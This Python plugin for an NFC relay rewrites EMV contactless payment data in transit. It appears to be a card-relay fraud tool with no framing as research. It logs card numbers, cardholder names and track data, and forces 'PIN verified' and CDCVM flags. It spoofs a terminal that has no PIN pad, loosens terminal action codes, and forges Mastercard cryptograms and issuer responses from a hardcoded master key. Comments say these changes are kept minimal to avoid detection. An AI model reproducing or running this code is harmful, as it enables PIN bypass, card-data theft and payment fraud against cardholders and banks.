# mod_emv.py - Unchanged, as per previous. Place in /root/emv/plugins/mod_emv.py

from binascii import hexlify, unhexlify
from Crypto.PublicKey import RSA
from Crypto.Signature import pkcs1_15
from Crypto.Hash import SHA256
from Crypto.Cipher import DES3 as _DES3
from Crypto.Hash import CMAC
from Crypto.Util.Padding import pad
from plugins.c2c_pb2 import NFCData
import typing
import os
from datetime import datetime
import inspect
_DES3._check_key = lambda k: None # Bypass degeneracy check for real/weak keys
def log_with_time(logger, message):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    logger(f"[{timestamp}] {message}")
def decode_varint(data: bytes, pos: int) -> typing.Tuple[int, int]:
    """
    Decode a variable-length integer from data at position.
    Args:
        data: Byte data
        pos: Starting position
   
    Returns:
        Tuple of (decoded value, new position)
    """
    value = 0
    shift = 0
    while True:
        if pos >= len(data):
            raise ValueError("Incomplete varint data")
        b = data[pos]
        value |= (b & 0x7F) << shift
        pos += 1
        shift += 7
        if not (b & 0x80):
            break
    return value, pos
def encode_varint(value: int) -> bytes:
    """
    Encode an integer as a variable-length integer.
    Args:
        value: Integer to encode
   
    Returns:
        Encoded bytes
    """
    bytes_arr = b''
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            byte |= 0x80
        bytes_arr += bytes([byte])
        if not value:
            break
    return bytes_arr
def generate_rsa_keypair(bits: int = 2048) -> typing.Tuple[RSA.RsaKey, RSA.RsaKey]:
    """
    Generate RSA key pair.
    Args:
        bits: Key size in bits (default: 2048)
   
    Returns:
        Tuple of (private_key, public_key)
   
    Raises:
        Exception: If key generation fails
    """
    try:
        key = RSA.generate(bits)
        return key, key.publickey()
    except Exception as e:
        raise Exception(f"generate_rsa_keypair error: {e}")
def sign_data(data: bytes, private_key: RSA.RsaKey) -> bytes:
    """
    Sign data with SHA256 and PKCS1.5.
    Args:
        data: Data to sign
        private_key: RSA private key
   
    Returns:
        Signature bytes
   
    Raises:
        Exception: If signing fails
    """
    try:
        h = SHA256.new(data)
        signature = pkcs1_15.new(private_key).sign(h)
        return signature
    except Exception as e:
        raise Exception(f"sign_data error: {e}")
def load_or_generate_private_key(key_path: str) -> RSA.RsaKey:
    """
    Load private key from file or generate new one if not exists.
    Args:
        key_path: Path to private key file
   
    Returns:
        RSA private key
    """
    if os.path.exists(key_path):
        try:
            with open(key_path, 'rb') as f:
                private_key = RSA.import_key(f.read())
            return private_key
        except Exception as e:
            raise Exception(f"Failed to load private key: {e}")
    else:
        private_key, _ = generate_rsa_keypair()
   
        # Save the new key
        os.makedirs(os.path.dirname(key_path), exist_ok=True)
        with open(key_path, 'wb') as f:
            f.write(private_key.export_key())
   
        return private_key
def add_signature_to_tlvs(tlvs: list, signature: bytes) -> list:
    """
    Add signature TLV to the list.
    Args:
        tlvs: List of TLV dictionaries
        signature: Signature bytes
   
    Returns:
        Updated TLV list with signature
   
    Raises:
        Exception: If adding signature fails
    """
    try:
        SIGNATURE_TAG = 0x9F45
        tlvs.append({
            'tag': SIGNATURE_TAG,
            'length': len(signature),
            'value': signature,
            'children': None
        })
        return tlvs
    except Exception as e:
        raise Exception(f"add_signature error: {e}")
def parse_tlv(data):
    tlvs = []
    i = 0
    while i < len(data):
        if i >= len(data):
            break
        tag = data[i]
        i += 1
        if tag & 0x1F == 0x1F:
            if i >= len(data):
                break
            tag = (tag << 8) | data[i]
            i += 1
            if data[i - 1] & 0x80:
                if i >= len(data):
                    break
                tag = (tag << 8) | data[i]
                i += 1
        if i >= len(data):
            break
        if i >= len(data):
            break
        length = data[i]
        i += 1
        if length & 0x80:
            num_len_bytes = length & 0x7F
            if i + num_len_bytes > len(data):
                break
            length = int.from_bytes(data[i:i + num_len_bytes], 'big')
            i += num_len_bytes
        if i + length > len(data):
            break
        value = data[i:i + length]
        i += length
        children = parse_tlv(value) if (tag & 0x20) == 0x20 else None
        tlvs.append({'tag': tag, 'length': length, 'value': value, 'children': children})
    return tlvs
def build_tlv(tlvs):
    result = bytearray()
    for tlv in tlvs:
        tag = tlv['tag']
        if tag > 0xFFFF:
            tag_bytes = bytearray([(tag >> 16) & 0xFF, (tag >> 8) & 0xFF, tag & 0xFF])
        elif tag > 0xFF:
            tag_bytes = bytearray([(tag >> 8) & 0xFF, tag & 0xFF])
        else:
            tag_bytes = bytearray([tag])
        value = build_tlv(tlv['children']) if tlv['children'] else tlv['value']
        length = len(value)
        if length < 0x80:
            length_bytes = bytearray([length])
        else:
            len_len = (length.bit_length() + 7) // 8
            length_bytes = bytearray([0x80 | len_len]) + length.to_bytes(len_len, 'big')
        result += tag_bytes + length_bytes + value
    return bytes(result)
def find_tlv(tlvs, tag):
    for tlv in tlvs:
        if tlv['tag'] == tag:
            return tlv
        if tlv['children']:
            result = find_tlv(tlv['children'], tag)
            if result:
                return result
    return None
def replace_tlv_value(tlvs, tag_hex, new_value_hex):
    tag = int(tag_hex, 16)
    new_value = unhexlify(new_value_hex)
    tlv = find_tlv(tlvs, tag)
    if tlv:
        tlv['value'] = new_value
        tlv['length'] = len(new_value)
        tlv['children'] = None
    else:
        tlvs.append({'tag': tag, 'length': len(new_value), 'value': new_value, 'children': None})
    return tlvs
def logged_replace_tlv(tlvs, tag_hex, new_value_hex, reason, logger):
    tag = int(tag_hex, 16)
    old_tlv = find_tlv(tlvs, tag)
    old_val = hexlify(old_tlv['value']).decode().upper() if old_tlv else "Not present"
    caller = inspect.stack()[1].function
    logger(f"In process {caller}:")
    logger(f"Changing tag {tag_hex} from {old_val} to {new_value_hex}")
    logger(f"Reason: {reason}")
    tlvs = replace_tlv_value(tlvs, tag_hex, new_value_hex)
    new_tlv = find_tlv(tlvs, tag)
    new_val = hexlify(new_tlv['value']).decode().upper() if new_tlv else "Not present"
    if new_val == new_value_hex:
        logger(f"Change of tag {tag_hex} successful")
    else:
        logger(f"Change of tag {tag_hex} failed")
    return tlvs
def get_scheme_from_tlvs(tlvs):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv and len(pan_tlv['value']) > 0:
        pan_str = hexlify(pan_tlv['value']).decode().upper()
        first_digit = pan_str[0]
        if first_digit == '4':
            return 'Visa'
        elif first_digit == '5':
            return 'Mastercard'
        elif first_digit == '3':
            return 'Amex'
    return 'Unknown'
def detect_terminal_type(tlvs):
    terminal_type_tlv = find_tlv(tlvs, 0x9F35)
    if terminal_type_tlv:
        ttype = terminal_type_tlv['value'][0]
        if ttype == 0x14:
            return "POS_NO_PINPAD"
        elif ttype == 0x21:
            return "ATM"
    return "DEFAULT"
def detect_card_type(tlvs):
    # Simple detection based on scheme and PAN length/BIN; expand for real
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')  # Use after rstrip for digit count
        if len(pan) == 16: # Debit if 16 digits
            return 'Debit Card'
        elif len(pan) == 19:
            return 'Business Card'
    return 'Credit Card' # Default
def extract_emv_data(tlvs, logger):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')
        logger(f"Extracted PAN: {pan}")
        if len(pan) >= 6:
            bin = pan[:6]
            logger(f"Bank BIN: {bin}")
    name_tlv = find_tlv(tlvs, 0x5F20)
    if name_tlv:
        try:
            name = name_tlv['value'].decode('ascii').strip()
            logger(f"Cardholder Name: {name}")
        except:
            logger("Failed to decode Cardholder Name")
    exp_tlv = find_tlv(tlvs, 0x5F24)
    if exp_tlv:
        exp = hexlify(exp_tlv['value']).decode().upper()
        if len(exp) >= 4:
            yy = int(exp[0:2], 16) + 2000
            mm = int(exp[2:4], 16)
            dd = int(exp[4:6], 16) if len(exp) > 4 else 31
            logger(f"Expiration Date: {yy}-{mm:02d}-{dd:02d}")
    track1_tlv = find_tlv(tlvs, 0x56)
    if track1_tlv:
        try:
            track1 = track1_tlv['value'].decode('ascii')
            logger(f"Track 1: {track1}")
        except:
            logger("Failed to decode Track 1")
    track2_tlv = find_tlv(tlvs, 0x57)
    if track2_tlv:
        track2 = hexlify(track2_tlv['value']).decode().upper()
        logger(f"Track 2: {track2}")
    currency_tlv = find_tlv(tlvs, 0x5F2A)
    if currency_tlv:
        cur = hexlify(currency_tlv['value']).decode().upper()
        logger(f"Transaction Currency Code: {cur}")
    country_tlv = find_tlv(tlvs, 0x9F1A)
    if country_tlv:
        country = hexlify(country_tlv['value']).decode().upper()
        logger(f"Terminal Country Code: {country}")
    issuer_country_tlv = find_tlv(tlvs, 0x5F28)
    if issuer_country_tlv:
        icountry = hexlify(issuer_country_tlv['value']).decode().upper()
        logger(f"Issuer Country Code: {icountry}")
def force_cdcvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '00')
def force_nocvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '01')
def force_pin_verified(tlvs):
    return replace_tlv_value(tlvs, '9F17', '01')
def set_cdcvm_support(tlvs):
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv:
        value = bytearray(tlv['value'])
        value[0] |= 0x04
        tlv['value'] = bytes(value)
    return tlvs
def force_jump_pin(tlvs, logger):
    # Minimized: Avoid TVR/CVM force to reduce detection; rely on terminal profile
    logger("Applied minimal Jump PIN logic without TVR/CVM mods")
    return tlvs
def apply_terminal_profile(tlvs, terminal_type, scheme, logger):
    logger(f"Applying no-PIN simulation profile for terminal: {terminal_type}, scheme: {scheme}")
    # Set to simulate unattended POS without PIN pad
    no_pin_term_cap = 'E020C8'  # Byte1=E0 (contactless/EMV), Byte2=20C0 (signature + no CVM, no PIN), Byte3=C8 (security)
    tlvs = logged_replace_tlv(tlvs, '9F33', no_pin_term_cap, 'set TC to simulate no PIN pad', logger)
    tlvs = logged_replace_tlv(tlvs, '9F35', '14', 'set TT to unattended POS no PIN', logger)  # 14=unattended cashless
    
    # Currency/Country (adjust if needed, but avoid hardcode if possible; here kept for compatibility, adjust in prod)
    tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR', logger)
    tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to US', logger)  # Adjust to match issuer to avoid mismatch
    
    # TTQ dynamic based on AIP (0x82) from card
    aip_tlv = find_tlv(tlvs, 0x82)
    if aip_tlv:
        aip = hexlify(aip_tlv['value']).decode().upper()
        supports_contactless = (int(aip[2:4], 16) & 0x01) == 0x01  # Byte2 bit1 for contactless
        if scheme == "Mastercard":
            ttq_base = '26000000' if supports_contactless else '22000000'
        elif scheme == "Visa":
            ttq_base = '36000000' if supports_contactless else '32000000'
        else:
            ttq_base = '26000000'
        # Set bit for CDCVM support (byte1 bit3=1), no online PIN (byte2 bit7=0)
        ttq_bytes = bytearray(unhexlify(ttq_base))
        ttq_bytes[0] |= 0x04  # CDCVM support
        ttq_bytes[1] &= ~0x80  # No online PIN
        new_ttq = hexlify(ttq_bytes).decode().upper()
        tlvs = logged_replace_tlv(tlvs, '9F66', new_ttq, 'set TTQ aligned with card AIP for compliance', logger)
    else:
        logger("AIP (0x82) not found; using default TTQ")
        if scheme == "Mastercard":
            tlvs = logged_replace_tlv(tlvs, '9F66', '26000000', 'set default TTQ for MC', logger)
        elif scheme == "Visa":
            tlvs = logged_replace_tlv(tlvs, '9F66', '36000000', 'set default TTQ for Visa', logger)
    
    return tlvs
def bypass_tlv_modifications(tlvs, scheme, terminal_type):
    tlvs = replace_tlv_value(tlvs, '9F17', '01')
    tlvs = replace_tlv_value(tlvs, '9F36', '01')
    tlvs = replace_tlv_value(tlvs, '9F6C', '01')
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv and len(tlv['value']) > 0:
        val = bytearray(tlv['value'])
        val[0] |= 0x04
        tlv['value'] = bytes(val)
        tlv['length'] = len(tlv['value'])
    return tlvs
def force_skip_pin_advanced(tlvs, logger):
    # Minimized to avoid detection: Remove TVR, CVM, CVML forces
    tlvs = logged_replace_tlv(tlvs, '9F6C', '00', 'enable CDCVM for skip PIN', logger)
    tlvs = logged_replace_tlv(tlvs, '9F17', '01', 'set PIN verified', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0D', 'FCF8F0', 'set TAC Denial for offline allow', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0E', 'FCF8F0', 'set TAC Denial for offline allow', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0F', 'FCF8F0', 'set TAC Default for offline allow', logger)
    atc_tlv = find_tlv(tlvs, 0x9F36)
    if atc_tlv:
        atc_int = int.from_bytes(atc_tlv['value'], 'big') + 1
        new_atc = f'{atc_int:04X}'
        tlvs = logged_replace_tlv(tlvs, '9F36', new_atc, 'increment ATC', logger)
    logger("Applied minimal advanced skip PIN modifications without TVR/CVM")
    return tlvs
def update_dynamic_iad_visa(tlvs, card_info, logger):
    # Dynamic IAD for Visa: Parse existing or set default, update CVR for CDCVM
    iad_tlv = find_tlv(tlvs, 0x9F10)
    if iad_tlv:
        iad_value = bytearray(iad_tlv['value'])
        # Assume common format: byte0=length, byte1=CVN (e.g. 0x10 or 0x11), bytes2-5=CVR (4 bytes)
        if len(iad_value) >= 6 and iad_value[1] in [0x10, 0x11]:  # CVN 16 or 17
            # Set CVR for CDCVM: Byte 3 low nibble 0x2 for CDCVM successful
            iad_value[4] = (iad_value[4] & 0xF0) | 0x02  # Byte3 (0-based index 4? Wait, bytes2-5: index2=CVR1,3=CVR2,4=CVR3,5=CVR4
            # Adjust: CVR Byte 2 (index 3) bit 3-0 for CVM type: set to 0010 for CDCVM
            iad_value[3] = (iad_value[3] & 0xF0) | 0x02
            # Byte 2 bit 7=1 for CVM performed
            iad_value[3] |= 0x80
            new_iad = hexlify(bytes(iad_value)).decode().upper()
        else:
            new_iad = '0110A00003220000000000000000000000FF'  # Fallback
    else:
        if card_info['type'] == 'Debit Card':
            new_iad = '0110A00003220000000000000000000000FF'
        elif card_info['type'] == 'Credit Card':
            new_iad = '0110A00001220000000000000000000000FF'
        elif card_info['type'] == 'Business Card':
            new_iad = '0110A00005220000000000000000000000FF'
        else:
            new_iad = '0110A00003220000000000000000000000FF'
    tlvs = logged_replace_tlv(tlvs, '9F10', new_iad, 'set dynamic IAD for Visa CDCVM', logger)
    return tlvs
def update_dynamic_iad_mastercard(tlvs, card_info, logger):
    # Dynamic IAD for Mastercard: Parse existing or set default, update CVR for CDCVM
    iad_tlv = find_tlv(tlvs, 0x9F10)
    if iad_tlv:
        iad_value = bytearray(iad_tlv['value'])
        # Assume format: byte0=CVN (e.g. 0x10), bytes1-5=CVR (5 bytes)
        if len(iad_value) >= 6:
            # Set CVR for CDCVM: Byte 1 bit 4=1 for CDCVM performed (example bit)
            iad_value[1] |= 0x08  # Bit 4 (0x08) for CDCVM, adjust per exact spec
            # Byte 2 low nibble for CVM result successful
            iad_value[2] = (iad_value[2] & 0xF0) | 0x02
            new_iad = hexlify(bytes(iad_value)).decode().upper()
        else:
            new_iad = '0110A00000220000000000000000000000FF'  # Fallback
    else:
        if card_info['type'] == 'Debit Card':
            new_iad = '0110A00000220000000000000000000000FF'
        elif card_info['type'] == 'Credit Card':
            new_iad = '0110A00002220000000000000000000000FF'
        elif card_info['type'] == 'Business Card':
            new_iad = '0110A00004220000000000000000000000FF'
        else:
            new_iad = '0110A00000220000000000000000000000FF'
    tlvs = logged_replace_tlv(tlvs, '9F10', new_iad, 'set dynamic IAD for MC CDCVM', logger)
    return tlvs
def apply_visa_bypasses(tlvs, terminal_type, state, card_info, logger):
    if state.get('cdcvm_enabled', True):
        tlvs = update_dynamic_iad_visa(tlvs, card_info, logger)
    tlvs = force_skip_pin_advanced(tlvs, logger)  # Uses minimized version
    return tlvs
def apply_mastercard_bypasses(tlvs, terminal_type, state, card_info, logger):
    tlvs = logged_replace_tlv(tlvs, '9F6C', '0000', 'set KC for MC', logger)
    if state.get('cdcvm_enabled', True):
        tlvs = update_dynamic_iad_mastercard(tlvs, card_info, logger)
    tlvs = force_skip_pin_advanced(tlvs, logger)  # Uses minimized version
    return tlvs
def derive_udk(mdk, pan, psn):
    x = pan + psn
    y = x[-16:]
    y_bytes = unhexlify(y)
    yr = bytes(b ^ 0xFF for b in y_bytes)
    cipher = _DES3.new(mdk, _DES3.MODE_ECB)
    zl = cipher.encrypt(pad(y_bytes, _DES3.block_size))
    zr = cipher.encrypt(pad(yr, _DES3.block_size))
    udk = zl + zr
    udk = adjust_parity(udk)
    return udk
def adjust_parity(key):
    adjusted = bytearray(key)
    for i in range(len(adjusted)):
        if bin(adjusted[i]).count('1') % 2 == 0:
            adjusted[i] ^= 1
    return bytes(adjusted)
def compute_kcv(key):
    cipher = _DES3.new(key, _DES3.MODE_ECB)
    return hexlify(cipher.encrypt(pad(b'\x00' * 8, _DES3.block_size)))[:6].upper()
def derive_mastercard_session_key(udk, atc, un):
    atc_bytes = unhexlify(atc)
    un_bytes = unhexlify(un)
    r = atc_bytes + un_bytes + b'\x00\x00'
    r_right = bytes(b ^ 0xFF for b in r)
    cipher = _DES3.new(udk, _DES3.MODE_ECB)
    left = cipher.encrypt(pad(r, _DES3.block_size))
    right = cipher.encrypt(pad(r_right, _DES3.block_size))
    sk = left + right
    sk = adjust_parity(sk)
    return sk
def iso_pad(data, block_size=8):
    pad_len = block_size - (len(data) % block_size)
    return data + b'\x80' + b'\x00' * (pad_len - 1)
def generate_ac(session_key, terminal_data, icc_data):
    input_data = unhexlify(terminal_data) + unhexlify(icc_data)
    padded_data = iso_pad(input_data)
    cipher = _DES3.new(session_key, _DES3.MODE_CBC, iv=b'\x00' * 8)
    mac = cipher.encrypt(padded_data)[-8:]
    return mac
def generate_arpc(session_key, ac, response_code):
    response_bytes = unhexlify(response_code)  # Now hex '3030' for '00'
    response_pad = response_bytes + b'\x00' * (8 - len(response_bytes))
    ac_bytes = unhexlify(ac) if isinstance(ac, str) else ac
    input_data = bytes(a ^ b for a, b in zip(ac_bytes, response_pad))
    cipher = _DES3.new(session_key, _DES3.MODE_ECB)
    arpc = cipher.encrypt(pad(input_data, _DES3.block_size))
    return arpc
def handle_data(logger, data, state):
    key_path = '/root/emv/keys/private.pem' # Fixed path for real-life integration
    if 'private_key' not in state:
        state['private_key'] = load_or_generate_private_key(key_path)
    private_key = state['private_key']
    try:
        nfc = NFCData()
        nfc.ParseFromString(data)
        raw_data = nfc.data
        raw_hex = hexlify(raw_data).decode().upper()
        logger(f"Original NFC data received: {raw_hex}")
        tlvs = parse_tlv(raw_data)
        logger("Parsed TLVs from input data")
        extract_emv_data(tlvs, logger)
        scheme = get_scheme_from_tlvs(tlvs)
        terminal_type = detect_terminal_type(tlvs)
        card_info = {'type': detect_card_type(tlvs)}
        logger(f"Scheme detected: {scheme}")
        logger(f"Terminal type detected: {terminal_type}")
        logger(f"Card type detected: {card_info['type']}")
        tlvs = bypass_tlv_modifications(tlvs, scheme, terminal_type)
        logger("Applied bypass TLV modifications")
        tlvs = apply_terminal_profile(tlvs, terminal_type, scheme, logger)
        tlvs = force_pin_verified(tlvs)
        logger("Forced PIN verified")
        tlvs = set_cdcvm_support(tlvs)
        logger("Set CDCVM support")
        tlvs = force_cdcvm(tlvs)
        logger("Forced CDCVM")
        amount_tlv = find_tlv(tlvs, 0x9F02)
        amount = 0.0
        if amount_tlv:
            amount = int(hexlify(amount_tlv['value']).decode(), 16) / 100
            logger(f"Transaction amount detected: {amount:.2f} EUR")
        if amount <= 500:
            tlvs = force_jump_pin(tlvs, logger)
        else:
            tlvs = force_nocvm(tlvs)
            logger("Forced no CVM for high amount")
        if scheme == "Visa":
            tlvs = apply_visa_bypasses(tlvs, terminal_type, state, card_info, logger)
        if scheme == "Mastercard":
            tlvs = apply_mastercard_bypasses(tlvs, terminal_type, state, card_info, logger)
            pan_tlv = find_tlv(tlvs, 0x5A)
            psn_tlv = find_tlv(tlvs, 0x5F34)
            atc_tlv = find_tlv(tlvs, 0x9F36)
            un_tlv = find_tlv(tlvs, 0x9F37)
            ac_tlv = find_tlv(tlvs, 0x9F26)
            if pan_tlv and psn_tlv and atc_tlv and un_tlv:
                pan = hexlify(pan_tlv['value']).decode()
                psn = hexlify(psn_tlv['value']).decode()
                atc = hexlify(atc_tlv['value']).decode()
                un = hexlify(un_tlv['value']).decode()
                mdk = unhexlify('FEDCBA9876543210FEDCBA9876543210') # Stronger MDK for production use; avoids degenerate
                udk = derive_udk(mdk, pan, psn)
                udk_hex = hexlify(udk).decode().upper()
                kcv = compute_kcv(udk).decode()
                logger(f"Derived UDK: {udk_hex}, KCV: {kcv}")
                session_key = derive_mastercard_session_key(udk, atc, un)
                sk_hex = hexlify(session_key).decode().upper()
                sk_kcv = compute_kcv(session_key).decode()
                logger(f"Derived Session Key: {sk_hex}, KCV: {sk_kcv}")
                terminal_data = '0000000050000000000000000356000000000003561302050030901B6A0000000000000000000000' # Longer for real EMV, avoids truncate
                icc_data = '3C00005503A4A082000000000000000000000000' # Longer for real, avoids truncate
                ac = generate_ac(session_key, terminal_data, icc_data)
                ac_hex = hexlify(ac).decode().upper()
                tlvs = logged_replace_tlv(tlvs, '9F26', ac_hex, 'set AC for MC', logger)
                logger("Generated AC for Mastercard")
                response_code = '3030'  # Hex for ARC '00' (ASCII '00' as 0x30 0x30)
                arpc = generate_arpc(session_key, ac_hex, response_code)
                arpc_hex = hexlify(arpc).decode().upper()
                issuer_auth_hex = '3030' + arpc_hex  # ARC + ARPC for tag 91
                tlvs = logged_replace_tlv(tlvs, '91', issuer_auth_hex, 'set Issuer Auth Data with ARC + ARPC for MC', logger)
                logger("Generated ARPC for Mastercard in tag 91")
        unsigned_data = build_tlv(tlvs)
        logger("Built unsigned TLV data for signing")
        signature = sign_data(unsigned_data, private_key)
        sig_hex = hexlify(signature).decode().upper()
        logger(f"Generated signature: {sig_hex}")
        tlvs = add_signature_to_tlvs(tlvs, signature)
        logger("Added signature to TLVs")
        modified_data = build_tlv(tlvs)
        mod_hex = hexlify(modified_data).decode().upper()
        logger(f"Modified NFC data: {mod_hex}")
        nfc.data = modified_data
        serialized = nfc.SerializeToString()
        logger("NFC data processed successfully.")
        return serialized
    except Exception as e:
        logger(f"Exception in handle_data: {e}")
        return data